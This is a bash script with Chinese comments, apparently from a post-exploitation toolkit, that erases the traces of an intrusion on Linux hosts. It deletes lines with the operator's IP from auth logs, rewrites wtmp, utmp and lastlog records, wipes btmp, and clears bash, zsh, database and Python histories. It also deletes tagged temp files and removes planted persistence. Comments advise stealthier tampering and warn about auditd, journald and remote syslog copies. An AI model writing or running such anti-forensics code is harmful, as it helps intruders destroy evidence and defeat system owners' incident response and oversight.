#!/usr/bin/env bash
# ==============================================================================
# cleanup-linux.sh — Linux 清场：登录/认证日志、shell 历史、临时目录、持久化项
#
# 默认只打印不执行；加 --execute 才动手（--dry-run 强制保持只打印）。
#
# 对应作战卡：
#   domains/post-exp-ops/anti-forensics/ANTI-FORENSICS-MANUAL.md
#   domains/malware-dfir/dfir/log-evasion/references/linux-log-evasion.md
#     §1.4 wtmp/utmp/btmp/lastlog 二进制结构；§4.2 utmpdump 编辑法
#     §4.3 auditd 副作用；§5 对照表（.bash_history -> unset HISTFILE）
#   domains/post-exp-ops/persistence/PERSISTENCE-LINUX.md（落点与清场命令）
#
# 用法：
#   sudo ./cleanup-linux.sh [--logs] [--history] [--tmp] [--persist TAG] [--dry-run] [--execute]
# ==============================================================================

set -u
: "${USER:=$(id -un 2>/dev/null || echo unknown)}"

DO_LOGS=0
DO_HISTORY=0
DO_TMP=0
PERSIST_TAG=""
DRY=1
IP_FILTER=""
UID_FILTER=""
TMP_TAG=""
LOGS=""

usage() {
cat <<'EOF'
cleanup-linux.sh — Linux 清场（默认只打印，--execute 才动手）

用法:
  sudo ./cleanup-linux.sh [--logs] [--history] [--tmp] [--persist TAG]
                          [--ip 10.10.14.7] [--uid 1000] [--tmp-tag mytag]
                          [--dry-run] [--execute]

开关:
  --logs        清认证/登录记录：
                  /var/log/auth.log（Debian）或 /var/log/secure（RHEL）
                  /var/log/wtmp + /var/run/utmp（utmpdump 编辑法）
                  /var/log/btmp、/var/log/lastlog
  --history     清 shell 历史：unset HISTFILE + 清 ~/.bash_history（打印实时写盘问题的处理）
  --tmp         清 /tmp /var/tmp /dev/shm 下属自己的文件（按 --tmp-tag 匹配文件名）
  --persist TAG 调 linux-persist.sh --remove --tag TAG 清持久化项
  --ip <ip>     --logs 用：只删含该 IP 的行（比整卷清空隐蔽得多）
  --uid <n>     --logs 用：只清该 UID 的 lastlog 记录（默认整文件清）
  --tmp-tag <t> --tmp 用：清理文件名含 <t> 的文件
  --dry-run     强制只打印（默认就是）
  --execute     真执行
  -h, --help    显示本帮助

顺序建议: 先清持久化项 -> 再清 tmp -> 再 logs -> 最后 history（history 必须在你退出本次会话前处理，否则退出时被重写一遍）。
风险等级: 高（动的是认证日志与二进制登录记录；改错会让 last/lastb/lastlog 读不出东西）
EOF
}

while [ $# -gt 0 ]; do
  case "$1" in
    --logs)      DO_LOGS=1; shift ;;
    --history)   DO_HISTORY=1; shift ;;
    --tmp)       DO_TMP=1; shift ;;
    --persist)   PERSIST_TAG="${2:-}"; shift 2 ;;
    --ip)        IP_FILTER="${2:-}"; shift 2 ;;
    --uid)       UID_FILTER="${2:-}"; shift 2 ;;
    --tmp-tag)   TMP_TAG="${2:-}"; shift 2 ;;
    --dry-run)   DRY=1; shift ;;
    --execute)   DRY=0; shift ;;
    -h|--help)   usage; exit 0 ;;
    *) echo "未知参数: $1（--help 看用法）" >&2; exit 2 ;;
  esac
done

EUID_NOW="$(id -u)"
IS_ROOT=0
[ "$EUID_NOW" -eq 0 ] && IS_ROOT=1

say()  { printf '[*] %s\n' "$*"; }
dry()  { printf '[DRY] %s\n' "$*"; }
ok()   { printf '[OK ] %s\n' "$*"; }
note() { printf '[!!] %s\n' "$*"; }
skip() { printf '[--] %s\n' "$*"; }
side() { printf '     副作用: %s\n' "$*"; }

act() {
  _disp="$1"; _code="$2"
  if [ "$DRY" -eq 1 ]; then dry "$_disp"; return 0; fi
  say "EXEC  $_disp"
  if bash -c "$_code"; then ok "OK    $_disp"; return 0; fi
  note "FAIL  $_disp"; return 1
}

need_root() {
  if [ "$IS_ROOT" -eq 1 ]; then return 0; fi
  note "需要 root：$1（当前 uid=$EUID_NOW）—— 跳过"
  return 1
}

detect_authlog() {
  for f in /var/log/auth.log /var/log/secure; do
    [ -f "$f" ] && { printf '%s' "$f"; return 0; }
  done
  printf '%s' ''
}

# ==============================================================================
# 1. 认证 / 登录日志
# ==============================================================================
do_logs() {
  need_root "改写 /var/log 下的认证与登录记录" || return 0
  echo "--- 认证日志（auth.log / secure）---"
  local al; al="$(detect_authlog)"
  if [ -n "$al" ]; then
    if [ -n "$IP_FILTER" ]; then
      say "按 IP 过滤删除：$al（行数不变性最好，时间线仍连续）"
      act "sed -i '/$IP_FILTER/d' $al  （先备份到 /root/.${al##*/}.bak）" \
          "cp -a '$al' /root/.${al##*/}.bak 2>/dev/null; sed -i '/$IP_FILTER/d' '$al'; wc -l '$al'"
      side "删行后文件大小/mtime 变化，审计侧核对行号跳变仍可见；远程 syslog/auditd 有副本时本地删无效。"
    else
      say "未给 --ip：整卷截断 $al（最粗暴，日志出现「空窗」本身是强信号）"
      act ": > $al  （truncate，保留 inode 与属主）" "cp -a '$al' /root/.${al##*/}.bak 2>/dev/null; : > '$al'"
      act "或：rm -f $al && touch $al && chown syslog:adm $al && chmod 640 $al" \
          "rm -f '$al'; touch '$al'; chown syslog:adm '$al' 2>/dev/null; chmod 640 '$al'"
      side "截断留「空窗」（前后记录时间不连续）；删除重建则 inode/属主变化 + $MFT/$UsnJrnl 留删除记录。"
      note "更隐蔽的做法：--ip <你的IP> 只删自己那几行，或用 sed -i 's/<你的IP>/10.0.0.1/g' 替换成内网正常地址。"
    fi
  else
    skip "未找到 /var/log/auth.log 或 /var/log/secure（可能用 journald-only）"
  fi

  echo "--- wtmp / utmp（二进制，不能 sed）---"
  if command -v utmpdump >/dev/null 2>&1; then
    say "utmpdump 编辑法：文本导出 -> 过滤 -> 反写回二进制"
    if [ "$DRY" -eq 1 ]; then
      dry "utmpdump /var/log/wtmp > /tmp/wtmp.txt"
      dry "grep -v '${IP_FILTER:-<你的IP或主机名>}' /tmp/wtmp.txt > /tmp/wtmp_clean.txt   # 或用 sed -i 's/<你的IP>/10.0.0.1/g'"
      dry "utmpdump -r < /tmp/wtmp_clean.txt > /var/log/wtmp   # 先 cp -a /var/log/wtmp /root/.wtmp.bak"
      dry "utmpdump /var/run/utmp > /tmp/utmp.txt ; 编辑 ; utmpdump -r < /tmp/utmp.txt > /var/run/utmp"
    else
      if [ -f /var/log/wtmp ]; then
        cp -a /var/log/wtmp /root/.wtmp.bak
        utmpdump /var/log/wtmp > /tmp/wtmp.txt 2>/dev/null
        if [ -n "$IP_FILTER" ]; then
          grep -v "$IP_FILTER" /tmp/wtmp.txt > /tmp/wtmp_clean.txt
        else
          # 无 IP：删掉非 tty1..tty6/无主终端之外的可疑行由操作者手工处理，这里只做去重保序
          cp /tmp/wtmp.txt /tmp/wtmp_clean.txt
          note "未给 --ip：只导出了 /tmp/wtmp.txt，请人工删行后再 utmpdump -r 回写（脚本不猜要删哪条）"
        fi
        if [ -n "$IP_FILTER" ]; then
          utmpdump -r < /tmp/wtmp_clean.txt > /var/log/wtmp 2>/dev/null && ok "已回写 /var/log/wtmp"
        fi
        rm -f /tmp/wtmp.txt /tmp/wtmp_clean.txt
      else
        skip "/var/log/wtmp 不存在"
      fi
    fi
    side "wtmp 记录被改后 last 输出与 auth.log 的 Accepted 行对不上 = 典型矛盾点；两条要一起改。"
  else
    skip "无 utmpdump —— 退化方案：整文件截断 : > /var/log/wtmp（更粗暴，时间线直接断）"
  fi

  echo "--- btmp（失败登录）---"
  if [ -f /var/log/btmp ]; then
    act ": > /var/log/btmp  （整卷清空）" "cp -a /var/log/btmp /root/.btmp.bak 2>/dev/null; : > /var/log/btmp"
    side "lastb 变空；若之前有大量爆破记录，突然归零本身可疑。"
  else
    skip "/var/log/btmp 不存在"
  fi

  echo "--- lastlog（固定 292 字节/UID 记录）---"
  if [ -f /var/log/lastlog ]; then
    if [ -n "$UID_FILTER" ]; then
      say "只清 UID=$UID_FILTER 的 lastlog 记录（ll_time=4, ll_line=32, ll_host=256）"
      if [ "$DRY" -eq 1 ]; then
        dry "python3 -c \"off=$UID_FILTER*292; f=open('/var/log/lastlog','r+b'); f.seek(off); f.write(b'\\x00'*292)\""
        dry "或 dd if=/dev/zero of=/var/log/lastlog bs=292 seek=$UID_FILTER count=1 conv=notrunc"
      else
        cp -a /var/log/lastlog /root/.lastlog.bak 2>/dev/null
        if command -v python3 >/dev/null 2>&1; then
          python3 -c "
off = $UID_FILTER * 292
with open('/var/log/lastlog','r+b') as f:
    f.seek(off); f.write(b'\x00' * 292)
" && ok "已清 UID=$UID_FILTER 的 lastlog 记录（python3）"
        else
          dd if=/dev/zero of=/var/log/lastlog bs=292 seek="$UID_FILTER" count=1 conv=notrunc 2>/dev/null \
            && ok "已清 UID=$UID_FILTER 的 lastlog 记录（dd，每记录 292 字节）"
        fi
      fi
      side "只清目标 UID：其他用户记录保持原样，lastlog 列表看起来正常。"
    else
      act ": > /var/log/lastlog  （整卷清空，所有用户 lastlog 归零）" "cp -a /var/log/lastlog /root/.lastlog.bak 2>/dev/null; : > /var/log/lastlog"
      side "所有用户 lastlog 全空 = 「系统刚装好」的假象，与 /etc/shadow 年龄、文件系统时间矛盾。"
      note "更细的做法：--uid <目标UID> 只清自己那条。"
    fi
  else
    skip "/var/log/lastlog 不存在"
  fi

  note '清场自身的痕迹（必须预判）：'
  side 'auditd 若开着 execve 审计，sed/truncate 本身被记录（CONFIG_CHANGE / EXECVE）；auditctl -D 只删规则不删已有日志。'
  side 'journald 里 sshd/sudo/cron 的条目是另一份副本：journalctl --since ... 仍能查到；要一并处理得 vacuum 或直接删 /var/log/journal/<machine-id>。'
  side '远程 syslog（rsyslog/syslog-ng 转发）在别处有完整副本 —— 本地删得再干净也没用。'
  side '文件 mtime 全部变成"现在"：/var/log 目录 $SI 时间刷新是最容易被一眼看出的破绽。'
}

# ==============================================================================
# 2. shell 历史
# ==============================================================================
do_history() {
  echo "--- shell 历史 ---"
  note "实时写盘问题（先理解再动手）："
  side 'bash 默认在**退出时**把内存历史写回 HISTFILE；只清文件不清内存，退出时又长回来。'
  side '其他已开会话各自持有内存历史，它们退出时同样会重写 —— 必须同时处理那些会话（kill 掉或让它们 HISTFILE=/dev/null）。'
  side 'HISTIGNORE/HISTCONTROL=ignorespace 只影响新命令，不影响已写入的行。'
  side 'zsh 用 ~/.zsh_history，fish 用 ~/.local/share/fish/fish_history；MySQL/Python/psql 各有自己的 history 文件。'

  say "当前会话先断掉历史落盘（在**你自己的** shell 里执行，脚本无法改父进程）："
  echo '     unset HISTFILE; export HISTSIZE=0; history -c'
  echo '     # 或者从进机器第一秒就：export HISTFILE=/dev/null'

  for hf in "$HOME/.bash_history" "$HOME/.zsh_history" "$HOME/.local/share/fish/fish_history" "$HOME/.mysql_history" "$HOME/.psql_history" "$HOME/.python_history"; do
    [ -f "$hf" ] || continue
    act ": > $hf  （先备份到 $hf.bak）" "cp -a '$hf' '/root/.$(basename $hf).bak' 2>/dev/null || cp -a '$hf' '$hf.bak' 2>/dev/null; : > '$hf'"
    side "$hf 大小归零但 inode 保留；若用 rm 重建，inode 变化 + 目录 mtime 刷新更醒目。"
  done

  act "history -c && history -w （当前 shell 内存历史清空并写空文件）" "history -c 2>/dev/null; history -w 2>/dev/null || true"
  note "退出前再确认：cat ~/.bash_history 应为空；exit 之后不要再用会写历史的 shell 操作。"
  side 'auditd/EDR 侧的命令行记录是独立一份（execve），清 .bash_history 对它无效。'
}

# ==============================================================================
# 3. 临时目录
# ==============================================================================
do_tmp() {
  echo "--- /tmp /var/tmp /dev/shm ---"
  local tag="$TMP_TAG"
  if [ -z "$tag" ]; then
    note "未给 --tmp-tag：只列出候选（按 mtime 24h 内），不删任何东西"
  fi

  for d in /tmp /var/tmp /dev/shm; do
    [ -d "$d" ] || continue
    say "扫描 $d"
    if [ -n "$tag" ]; then
      local hits; hits="$(find "$d" -maxdepth 1 -name "*${tag}*" 2>/dev/null)"
      if [ -z "$hits" ]; then skip "  $d 下无含 '$tag' 的文件"; continue; fi
      printf '%s\n' "$hits" | sed 's/^/    /'
      if [ "$DRY" -eq 1 ]; then
        dry "find $d -maxdepth 1 -name '*${tag}*' -exec rm -rf {} +"
      else
        find "$d" -maxdepth 1 -name "*${tag}*" -exec rm -rf {} + 2>/dev/null
        ok "已删 $d 下含 '$tag' 的条目"
      fi
    else
      find "$d" -maxdepth 1 -mtime -1 2>/dev/null | head -30 | sed 's/^/    /'
    fi
    side "$d 目录 mtime 刷新；删除仍有 unallocated 残留（/tmp 若是 tmpfs 则仅内存，重启即无）。"
  done
  side '/dev/shm 是 tmpfs：不落盘，但进程仍持有打开的文件句柄时删除后空间不释放（df 看得到、du 看不到）。'
}

# ==============================================================================
# 4. 持久化项
# ==============================================================================
do_persist() {
  echo "--- 持久化项清理（tag=$PERSIST_TAG）---"
  if [ -z "$PERSIST_TAG" ]; then note "--persist 需要 tag 值：--persist mytag"; return 0; fi
  local lp; lp="$(dirname "$0")/linux-persist.sh"
  if [ ! -f "$lp" ]; then note "找不到 $lp（与 cleanup-linux.sh 放同一目录）"; return 0; fi

  if [ "$DRY" -eq 1 ]; then
    dry "bash $lp --remove --tag $PERSIST_TAG --execute"
    dry "清理后自检：bash $lp --list --tag $PERSIST_TAG"
  else
    bash "$lp" --remove --tag "$PERSIST_TAG" --execute
    ok "持久化项清理完成（细节见上面 linux-persist 输出）"
  fi
  side '删 systemd unit 会写 journal 的 stop/disable 记录；删 cron.d 文件在 auditd 的 PATH/WATCH 下留 unlink 记录。'
}

# ==============================================================================
# 主流程
# ==============================================================================
echo "== cleanup-linux ==  user=$USER  root=$IS_ROOT  模式=$([ "$DRY" -eq 1 ] && echo 'DRY-RUN（--execute 才动手）' || echo EXECUTE)"

if [ "$DO_LOGS" -eq 0 ] && [ "$DO_HISTORY" -eq 0 ] && [ "$DO_TMP" -eq 0 ] && [ -z "$PERSIST_TAG" ]; then
  usage
  exit 0
fi

if [ "$DRY" -eq 1 ]; then dry "默认 dry-run：只打印，加 --execute 才动手。"; fi

order=""
[ -n "$PERSIST_TAG" ] && order="$order persist"
[ "$DO_TMP" -eq 1 ] && order="$order tmp"
[ "$DO_LOGS" -eq 1 ] && order="$order logs"
[ "$DO_HISTORY" -eq 1 ] && order="$order history"
say "执行顺序：$order"

[ -n "$PERSIST_TAG" ] && do_persist
[ "$DO_TMP" -eq 1 ] && do_tmp
[ "$DO_LOGS" -eq 1 ] && do_logs
[ "$DO_HISTORY" -eq 1 ] && do_history

echo "== 收尾 =="
note "清理后自检：./verify.sh --days 1 ；last -f /var/log/wtmp | head ；lastb | head ；lastlog | head"
note "本次清理自身会留下：Shell 命令历史（若未清干净）、auditd execve、journald 副本、/var/log 目录 mtime、文件 inode 变化。"
[ "$DRY" -eq 1 ] && note "本次为 dry-run，未做任何删除。"

exit 0
